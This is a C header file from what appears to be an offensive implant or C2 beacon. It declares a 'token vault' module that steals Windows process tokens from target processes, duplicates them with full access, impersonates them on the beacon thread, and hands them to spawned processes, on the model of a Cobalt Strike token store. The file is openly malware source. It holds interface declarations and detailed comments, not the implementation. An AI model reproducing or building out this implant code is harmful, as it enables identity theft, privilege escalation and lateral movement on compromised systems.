#ifndef IMPLANT_TOKEN_H
#define IMPLANT_TOKEN_H

/*
 * Token vault (wire task type 24 "token"; docs/protocol.md "Token
 * vault"). Steals process tokens into a fixed slot table and impersonates
 * them on the beacon thread (SetThreadToken), the way a CS token-store
 * does: `token steal [pid] [label]` duplicates a process token into the
 * next free slot as a primary + impersonation handle PAIR, `token
 * impersonate <slot>` puts the impersonation half on the thread,
 * `token restore` reverts (rev2self) and `token list` shows the table.
 * Spawns hand their duplicated token to CreateProcessAsUserA directly
 * (no thread-token churn), so a vaulted identity survives spawns.
 *
 * Slots are 1-based (1..TOKEN_VAULT_SLOTS): the slot/pid rides the
 * task's TK_PID slot, where 0 means "absent" (the pid convention every
 * numeric task field follows).
 */

#include "implant.h"

#define TOKEN_VAULT_SLOTS 16 /* fixed slot table (docs/protocol.md) */

/* Steals a token into the vault. pid 0 = the implant's own process
 * token, otherwise the target process's (OpenProcess + OpenProcessToken);
 * the token is duplicated (TOKEN_ALL_ACCESS) as a primary +
 * impersonation PAIR — SetThreadToken rejects the primary with
 * ERROR_BAD_TOKEN_TYPE (1349), so thread impersonation uses the
 * impersonation half — and stored in the next free slot. *slot_out
 * receives the 1-based slot number; *err_out receives GetLastError on
 * failure. label may be NULL (operator note, shown by token_vault_list).
 * Returns 0 (stored), -1 (API failure / OOM) or -2 (vault full). */
int token_vault_steal(uint32_t pid, const char *label, int *slot_out,
                      DWORD *err_out);

/* Impersonates a vault slot's token on this thread (SetThreadToken).
 * slot is 1-based. Returns 0 (active), -1 (unknown/empty slot) or -2
 * (SetThreadToken failed; *err_out receives GetLastError). */
int token_vault_impersonate(uint32_t slot, DWORD *err_out);

/* Reverts thread impersonation (SetThreadToken(NULL, NULL)) and clears
 * the active marker. *was_active receives whether a slot WAS being
 * impersonated. Returns 0, or -1 when the revert call failed. */
int token_vault_restore(int *was_active);

/* Appends the vault listing to *sb (caller sb_init's it): leads with a
 * "current:" line naming the token the beacon thread runs under (the
 * impersonated slot, or the implant's own token when nothing is), then
 * one row per used slot — 1-based number (starred when impersonated),
 * user, integrity, source and label. */
void token_vault_list(strbuf *sb);

/* The slot's stored token handle (1-based slot; NULL when the slot is
 * empty or out of range) — callers resolve user/integrity for their
 * reports with it (tasks.c token_user_name / token_integrity_name). */
HANDLE token_vault_slot_token(uint32_t slot);

/* The 1-based slot currently impersonated, or 0 when the vault
 * impersonates nothing. */
int token_vault_active(void);

/* Re-applies the active impersonation after a caller's own thread-token
 * churn (defensive today: spawns hand the token to CreateProcessAsUserA
 * directly and no longer touch the thread token); a no-op when the
 * vault impersonates nothing. */
void token_vault_reapply(void);

#endif /* IMPLANT_TOKEN_H */
